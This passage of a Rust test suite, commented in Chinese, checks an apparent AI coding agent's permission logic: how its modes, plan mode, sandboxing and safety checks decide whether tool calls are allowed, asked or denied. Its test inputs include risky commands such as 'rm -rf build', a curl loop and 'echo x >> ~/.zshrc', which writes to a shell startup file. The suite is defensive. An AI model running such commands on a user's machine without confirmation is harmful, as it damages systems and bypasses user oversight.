        // allow 什么都没答。曾经的真实 bug：「全部放行」把这个 ask 收敛成
        // allow，卡片不弹，AskUserQuestion 的 call 拿着空选择跑，唯一的
        // 结局是"没有收到用户的选择"失败 —— 用户看到一张红色失败卡，
        // 问题却从没出现过。
        for mode in [
            PermissionMode::Unattended,
            PermissionMode::BypassPermissions,
            PermissionMode::Default,
        ] {
            assert_eq!(
                behavior(&decide(
                    &question_tool(),
                    &serde_json::json!({}),
                    &ctx_with(mode),
                    &RuleSet::default()
                )),
                "ask",
                "{mode:?} 下提问被吞掉了"
            );
        }
    }

    #[test]
    fn 全部放行档的放行只豁免提问() {
        // 上一条的反面：UserChoice 的豁免不能顺手把「全部放行」档的放行
        // 弄没了 —— 连安全检查它都压过（用户看着警告亲手选的档位）。
        let ctx = ctx_with(PermissionMode::Unattended);
        assert_eq!(
            behavior(&decide(
                &PermTool::writer("Write"),
                &input("/work/a.rs"),
                &ctx,
                &RuleSet::default()
            )),
            "allow"
        );
        assert_eq!(
            behavior(&decide(
                &PermTool::writer("Write"),
                &input("/work/.zshrc"),
                &ctx,
                &RuleSet::default()
            )),
            "allow",
            "「全部放行」连安全检查一起放行，这是它和 bypass 的区别"
        );
    }

    #[test]
    fn 提问在没人能答时是拒绝不是空答案() {
        // DontAsk 和子 agent（can_prompt_user=false）下没人能点卡片。
        // 收敛成 deny 模型立刻知道该换路；收敛成 allow 的话工具拿空选择
        // 跑，失败得更晚、报错更绕。
        assert_eq!(
            behavior(&decide(
                &question_tool(),
                &serde_json::json!({}),
                &ctx_with(PermissionMode::DontAsk),
                &RuleSet::default()
            )),
            "deny"
        );

        let mut ctx = ctx_with(PermissionMode::Unattended);
        ctx.can_prompt_user = false;
        assert_eq!(
            behavior(&decide(
                &question_tool(),
                &serde_json::json!({}),
                &ctx,
                &RuleSet::default()
            )),
            "deny",
            "「全部放行」的豁免只让提问活到弹窗，问不出去时仍然要拒"
        );
    }

    // ── 模式语义 ──────────────────────────────────────

    #[test]
    fn 只读工具在所有模式下都放行() {
        // 为只读操作弹窗只会训练用户无脑点"允许"
        let tool = PermTool::read_only("Read");
        for mode in [
            PermissionMode::Default,
            PermissionMode::DontAsk,
            PermissionMode::BypassPermissions,
            PermissionMode::Unattended,
        ] {
            assert_eq!(
                behavior(&decide(
                    &tool,
                    &input("/work/a.rs"),
                    &ctx_with(mode),
                    &RuleSet::default()
                )),
                "allow",
                "{mode:?}"
            );
        }
    }

    #[test]
    fn 规划模式拒绝写操作而不是询问() {
        // 用户进 plan 模式就是不想让它动手，问了也没用
        let tool = PermTool::writer("Write");
        let r = decide(
            &tool,
            &input("/work/a.rs"),
            &ctx_with(PermissionMode::Plan),
            &RuleSet::default(),
        );
        assert_eq!(behavior(&r), "deny");
    }

    /// 规划模式唯一放行的写操作：改计划文件本身。用户说"第三步改成 X"，
    /// 模型得能 Edit 它 —— 拦下的话规划模式里的计划只能整份重交。
    #[test]
    fn 规划模式放行计划文件的编辑_其余写仍拒() {
        let ctx = ctx_with(PermissionMode::Plan);
        for tool in ["Edit", "Write"] {
            let r = decide(
                &PermTool::writer(tool),
                &input("/work/.riot/plans/teller-abc123.plan.md"),
                &ctx,
                &RuleSet::default(),
            );
            assert_eq!(behavior(&r), "allow", "{tool} 改计划文件该放行：{r:?}");
        }
        // 放行要窄：同目录的非 .md、别的目录的 .md、非编辑工具都不算。
        for (tool, path) in [
            ("Edit", "/work/.riot/plans/run.sh"),
            ("Write", "/work/docs/plan.md"),
            ("Write", "/work/.riot/hooks.json"),
            ("Bash", "/work/.riot/plans/x.md"),
        ] {
            let r = decide(
                &PermTool::writer(tool),
                &input(path),
                &ctx,
                &RuleSet::default(),
            );
            assert_ne!(behavior(&r), "allow", "{tool} {path} 不该放行：{r:?}");
        }
    }

    #[test]
    fn 规划模式仍然允许只读() {
        let tool = PermTool::read_only("Read");
        assert_eq!(
            behavior(&decide(
                &tool,
                &input("/work/a.rs"),
                &ctx_with(PermissionMode::Plan),
                &RuleSet::default()
            )),
            "allow"
        );
    }

    // ── 三档各自的承诺 ────────────────────────────────
    //
    // 每次询问：会改东西的都问。自动：常规的直接做，只有危险操作才问 ——
    // 前提是有东西兜着。全部放行：什么都不问。

    fn sandboxed(mode: PermissionMode) -> PermissionContext {
        PermissionContext {
            sandboxed: true,
            ..ctx_with(mode)
        }
    }

    #[test]
    fn 每次询问_改文件和命令都问() {
        // 开不开沙箱都一样：这一档要的是"先让我看一眼"。
        for ctx in [ctx_with(PermissionMode::Default), sandboxed(PermissionMode::Default)] {
            for (tool, input) in [
                ("Edit", input("/work/a.rs")),
                ("Write", input("/work/a.rs")),
                ("Delete", input("/work/a.rs")),
                ("Bash", cmd("rm -rf build")),
                ("Custom", input("/work/a.rs")),
            ] {
                assert_eq!(
                    behavior(&decide(&PermTool::writer(tool), &input, &ctx, &RuleSet::default())),
                    "ask",
                    "{tool}（sandboxed={}）",
                    ctx.sandboxed
                );
            }
        }
    }

    #[test]
    fn 自动_常规的直接做() {
        // 改文件、删文件、别的工具：有没有沙箱都直接做（沙箱只管得着命令）。
        for ctx in [
            ctx_with(PermissionMode::BypassPermissions),
            sandboxed(PermissionMode::BypassPermissions),
        ] {
            for tool in ["Edit", "Write", "Delete", "Custom"] {
                assert_eq!(
                    behavior(&decide(
                        &PermTool::writer(tool),
                        &input("/work/a.rs"),
                        &ctx,
                        &RuleSet::default()
                    )),
                    "allow",
                    "{tool}（sandboxed={}）",
                    ctx.sandboxed
                );
            }
        }
    }

    #[test]
    fn 自动_危险操作仍要问() {
        for ctx in [
            ctx_with(PermissionMode::BypassPermissions),
            sandboxed(PermissionMode::BypassPermissions),
        ] {
            let r = decide(
                &PermTool::writer("Edit"),
                &input("/work/.git/config"),
                &ctx,
                &RuleSet::default(),
            );
            assert_eq!(behavior(&r), "ask", "{r:?}");
        }
    }

    /// 「自动」直接做的前提是有东西兜着。命令只有 OS 沙箱兜得住：没有沙箱
    /// （Windows 还没装、用户关了）时不替用户答，照常问。
    ///
    /// 少了这一条，「自动」在没有沙箱的机器上就是"任意命令不问就跑"，和
    /// 「全部放行」没有区别 —— 而它是所有平台的默认档。
    #[test]
    fn 自动_没有沙箱时命令要问() {
        let bare = ctx_with(PermissionMode::BypassPermissions);
        let boxed = sandboxed(PermissionMode::BypassPermissions);

        // 工具没表态的命令（没有规则命中、不是只读）。
        let plain = PermTool::writer("Bash");
        let r = decide(&plain, &cmd("rm -rf build"), &bare, &RuleSet::default());
        assert_eq!(behavior(&r), "ask", "{r:?}");
        assert!(
            matches!(&r, PermissionResult::Ask { reason, .. } if reason.is_routine_ask()),
            "这是例行询问，小模型可以先筛一遍：{r:?}"
        );
        assert_eq!(
            behavior(&decide(&plain, &cmd("rm -rf build"), &boxed, &RuleSet::default())),
            "allow",
            "有沙箱：直接做"
        );

        // 分析器看不懂的命令（循环、变量、heredoc）：同一条规矩。
        let murky = PermTool::writer("Bash").says(PermissionResult::Ask {
            message: ui_text!("tools.bash.complex.expansion", detail = "$X"),
            suggestions: Vec::new(),
            reason: DecisionReason::Unverifiable { what: "$X".into() },
        });
        assert_eq!(
            behavior(&decide(&murky, &cmd("echo $X"), &bare, &RuleSet::default())),
            "ask"
        );
        assert_eq!(
            behavior(&decide(&murky, &cmd("echo $X"), &boxed, &RuleSet::default())),
            "allow"
        );

        // 跑项目检查命令的工具同理：`cargo check` 会执行 build.rs。
        let checks = PermTool::writer("Diagnostics");
        assert_eq!(
            behavior(&decide(&checks, &serde_json::json!({}), &bare, &RuleSet::default())),
            "ask"
        );
        assert_eq!(
            behavior(&decide(&checks, &serde_json::json!({}), &boxed, &RuleSet::default())),
            "allow"
        );

        // 工具自己放行的（只读命令、用户写了 allow 规则的）不受影响。
        let harmless = PermTool::writer("Bash").says(PermissionResult::Allow {
            updated_input: None,
            reason: DecisionReason::Mode {
                mode: PermissionMode::BypassPermissions,
            },
        });
        assert_eq!(
            behavior(&decide(&harmless, &cmd("ls"), &bare, &RuleSet::default())),
            "allow"
        );
        // 用户点过"总是允许"的命令：规则说了算。
        let allowed = rules_of(vec![rule(
            "Bash",
            Some("rm -rf build"),
            RuleDecision::Allow,
            RuleSource::Session,
        )]);
        assert_eq!(
            behavior(&decide(&plain, &cmd("rm -rf build"), &bare, &allowed)),
            "allow"
        );
    }

    #[test]
    fn 全部放行_什么都不问_不看沙箱() {
        let ctx = ctx_with(PermissionMode::Unattended);
        for (tool, input) in [
            ("Edit", input("/work/a.rs")),
            ("Edit", input("/work/.git/config")),
            ("Delete", input("/work/a.rs")),
            ("Bash", cmd("rm -rf build")),
        ] {
            assert_eq!(
                behavior(&decide(&PermTool::writer(tool), &input, &ctx, &RuleSet::default())),
                "allow",
                "{tool} {input}"
            );
        }
    }

    // ── 规划和权限档是两个维度 ────────────────────────
    //
    // 规划管"能不能动手"，权限档管"动手之前问不问"，同时生效。下面每一条
    // 守的是其中一个方向：放行不能把规划的限制冲掉，规划也不能把放行冲掉。

    #[test]
    fn 规划的限制压过自动和全部放行() {
        // 早先进规划会把权限档覆盖成"规划"，所以这个组合不存在。拆开之后，
        // 规划的限制必须排在放行前面 —— 不然开着放行进规划就等于没进。
        for tier in [
            PermissionMode::BypassPermissions,
            PermissionMode::Unattended,
            PermissionMode::Default,
        ] {
            let ctx = planning_with(tier);
            for tool in ["Write", "Edit", "Delete", "Custom"] {
                let r = decide(&PermTool::writer(tool), &input("/work/a.rs"), &ctx, &RuleSet::default());
                assert_eq!(behavior(&r), "deny", "规划中 + {tier:?}：{tool} 不该动得了代码：{r:?}");
                assert!(
                    matches!(
                        r,
                        PermissionResult::Deny {
                            reason: DecisionReason::Mode { mode: PermissionMode::Plan },
                            ..
                        }
                    ),
                    "理由要说是规划模式拦的：{r:?}"
                );
            }
        }
    }

    #[test]
    fn 规划的限制压过整工具_ask_规则和安全检查() {
        // 这两处都会走 `finish_ask`，而「全部放行」在那里把询问收成放行。规划的限制
        // 排在它们后面的话，「规划 + 全部放行」下写 shell 启动脚本就直接放了。
        let ctx = planning_with(PermissionMode::Unattended);
        let ask_rule = rules_of(vec![rule("Write", None, RuleDecision::Ask, RuleSource::User)]);
        assert_eq!(
            behavior(&decide(&PermTool::writer("Write"), &input("/work/a.rs"), &ctx, &ask_rule)),
            "deny"
        );
        assert_eq!(
            behavior(&decide(&PermTool::writer("Write"), &input("/work/.zshrc"), &ctx, &RuleSet::default())),
            "deny"
        );
    }

    #[test]
    fn 规划中例行询问按权限档定() {
        // 这是拆开两个维度要修的那个问题：开着放行（现在的「自动」）进规划，侦察阶段
        // 每条看不懂的命令（循环里调 curl、heredoc 喂给脚本）都来问。
        let unverifiable = || {
            PermTool::writer("Bash").says(PermissionResult::Ask {
                message: ui_text!("tools.bash.complex.controlFlow", detail = "for u in …"),
                suggestions: Vec::new(),
                reason: DecisionReason::Unverifiable { what: "for".into() },
            })
        };
        let run = |ctx: &PermissionContext| behavior(&decide(&unverifiable(), &cmd("for u in a b; do curl $u; done"), ctx, &RuleSet::default()));
        let boxed = PermissionContext {
            sandboxed: true,
            ..planning_with(PermissionMode::BypassPermissions)
        };
        assert_eq!(run(&boxed), "allow", "「自动」管的就是这类询问");
        assert_eq!(
            run(&planning_with(PermissionMode::BypassPermissions)),
            "ask",
            "没有沙箱时「自动」不替用户放行命令，规划里也一样"
        );
        assert_eq!(run(&planning_with(PermissionMode::Unattended)), "allow");
        assert_eq!(run(&planning_with(PermissionMode::Default)), "ask", "每次询问的档照旧问");
        assert_eq!(run(&planning_with(PermissionMode::DontAsk)), "deny", "没人能答时仍然是拒绝");
        // 同意请求（陌生域名）同理。
        assert_eq!(
            behavior(&decide(
                &consent_tool(),
                &serde_json::json!({ "url": "https://example.com" }),
                &planning_with(PermissionMode::BypassPermissions),
                &RuleSet::default()
            )),
            "allow"
        );
    }

    #[test]
    fn 规划中安全发现照旧对放行免疫() {
        // 拆开不是放宽：工具报的安全发现（写 shell 启动脚本、出沙箱）在
        // 「规划 + 自动」下仍然要问，和不在规划时一样。
        let tool = PermTool::writer("Bash").says(PermissionResult::Ask {
            message: ui_text!("tools.bash.complex.sensitiveRedirect", detail = ">> ~/.zshrc"),
            suggestions: Vec::new(),
            reason: DecisionReason::SafetyCheck { safety: SafetyKind::ShellRc },
        });
        assert_eq!(
            behavior(&decide(
                &tool,
                &cmd("echo x >> ~/.zshrc"),
                &planning_with(PermissionMode::BypassPermissions),
                &RuleSet::default()
            )),
            "ask"
        );
    }

    #[test]
    fn 规划中只读和计划文件不受权限档影响() {
        for tier in [PermissionMode::Default, PermissionMode::BypassPermissions, PermissionMode::DontAsk] {
            let ctx = planning_with(tier);
            assert_eq!(
                behavior(&decide(&PermTool::read_only("Read"), &input("/work/a.rs"), &ctx, &RuleSet::default())),
                "allow",
                "{tier:?}"
            );
            // 计划文件是规划的产物：权限档再严也不为它弹窗。
            assert_eq!(
                behavior(&decide(
                    &PermTool::writer("Edit"),
                    &input("/work/.riot/plans/x.plan.md"),
                    &ctx,
                    &RuleSet::default()
                )),
                "allow",
                "{tier:?}"
            );
        }
    }

    #[test]
    fn 规划中工具自己放行的和用户写了_allow_规则的照旧放行() {
        // 拆开之前这两样在规划模式下就是放行的（工具的 allow 和 allow 规则都
        // 排在模式兜底前面）。提前判规划的限制不能顺手把它们拒了 —— CreatePlan
        // 就是靠"工具自己放行"在规划里跑的。
        let ctx = planning_with(PermissionMode::Default);
        let says_allow = PermTool::writer("CreatePlan").says(PermissionResult::Allow {
            updated_input: None,
            reason: DecisionReason::Sandbox,
        });
        assert_eq!(behavior(&decide(&says_allow, &input("/work/a"), &ctx, &RuleSet::default())), "allow");
        let allow_rule = rules_of(vec![rule("Write", None, RuleDecision::Allow, RuleSource::User)]);
        assert_eq!(
            behavior(&decide(&PermTool::writer("Write"), &input("/work/a.rs"), &ctx, &allow_rule)),
            "allow"
        );
    }

    #[test]
    fn 规划中凭证确认不算工具表态_该拒的照拒() {
        // 带 `${env:X}` 的写操作：工具说的是"要凭证确认"，那是叠上去的一道关，
        // 不是"这次可以做"。当成表态的话规划就从"不许动手"变成"问一下就做"。
        let creds = PermissionResult::Ask {
            message: UiText::new("x"),
            suggestions: vec![],
            reason: DecisionReason::SafetyCheck {
                safety: SafetyKind::Credentials,
            },
        };
        let ctx = planning_with(PermissionMode::BypassPermissions);
        assert_eq!(
            behavior(&decide(
                &PermTool::writer("Write").says(creds.clone()),
                &input("/work/a.rs"),
                &ctx,
                &RuleSet::default()
            )),
            "deny"
        );
        // 计划文件本身照常可改，凭证确认照问。
        assert_eq!(
            behavior(&decide(
                &PermTool::writer("Write").says(creds),
                &input("/work/.riot/plans/p.md"),
                &ctx,
                &RuleSet::default()
            )),
            "ask"
        );
    }

    #[test]
    fn 旧写法把规划放在权限档里也算规划() {
        // 漏改一处的后果必须是"还当它在规划"，不能是"规划的限制悄悄没了"。
        let mut ctx = ctx_with(PermissionMode::Default);
        ctx.mode = riot_protocol::permission::PermissionModeState(Some(PermissionMode::Plan));
        ctx.planning = false;
        assert!(ctx.is_planning());
        assert_eq!(ctx.tier(), PermissionMode::Default, "权限档按最严的算");
        assert_eq!(
            behavior(&decide(&PermTool::writer("Write"), &input("/work/a.rs"), &ctx, &RuleSet::default())),
            "deny"
        );
    }

    // ── 决策理由 ──────────────────────────────────────

    #[test]
    fn 每个决策都带理由() {
        // 用户报"为什么它问我这个"时要能立刻回答
        let cases = [
            (
                PermTool::writer("Write"),
                input("/work/a.rs"),
                ctx_with(PermissionMode::Default),
                RuleSet::default(),
            ),
            (
                PermTool::writer("Write"),
                input("/work/.git/x"),
                ctx_with(PermissionMode::BypassPermissions),
                RuleSet::default(),
            ),
            (
                PermTool::writer("Bash"),
                cmd("ls"),
                ctx_with(PermissionMode::Default),
                rules_of(vec![rule(
                    "Bash",
                    None,
                    RuleDecision::Deny,
                    RuleSource::Policy,
                )]),
            ),
        ];

        for (tool, inp, ctx, rules) in cases {
            let r = decide(&tool, &inp, &ctx, &rules);
            assert!(
                !matches!(r, PermissionResult::Passthrough),
                "决策链不该返回 Passthrough"
            );
            let has_reason = match &r {
                PermissionResult::Allow { .. }
                | PermissionResult::Ask { .. }
                | PermissionResult::Deny { .. } => true,
                PermissionResult::Passthrough => false,
            };
            assert!(has_reason);
        }
    }

    #[test]
    fn ask_带上可操作的建议() {
        // UI 的"永久同意"按钮要有东西可点
        let r = decide(
            &PermTool::writer("Write"),
            &input("/work/a.rs"),
            &ctx_with(PermissionMode::Default),
            &RuleSet::default(),
        );

        match r {
            PermissionResult::Ask { suggestions, .. } => {
                assert!(!suggestions.is_empty(), "没有建议的话弹窗只能一次次问");
            }
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn 模式兜底的建议是内容级而不是整工具() {
        // "总是允许 Write(/work/a.rs)" 和 "总是允许 Write（任何文件）"
        // 是两个完全不同量级的授权。弹窗上下文是具体文件，建议就该是它。
        let r = decide(
            &PermTool::writer("Write"),
            &input("/work/a.rs"),
            &ctx_with(PermissionMode::Default),
            &RuleSet::default(),
        );

        match r {
            PermissionResult::Ask { suggestions, .. } => match &suggestions[0] {
                PermissionUpdate::AddRule { pattern, .. } => {
                    assert_eq!(pattern.as_deref(), Some("/work/a.rs"));
                }
                other => panic!("{other:?}"),
            },
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn 建议默认只记住本次会话() {
        // 写进配置文件是更重的决定，该由用户在 UI 里显式选
        let r = decide(
            &PermTool::writer("Write"),
            &input("/work/a.rs"),
            &ctx_with(PermissionMode::Default),
            &RuleSet::default(),
        );

        match r {
            PermissionResult::Ask { suggestions, .. } => match &suggestions[0] {
                PermissionUpdate::AddRule { scope, .. } => {
                    assert_eq!(*scope, UpdateScope::Session);
                }
                other => panic!("{other:?}"),
            },
            other => panic!("{other:?}"),
        }
    }
}
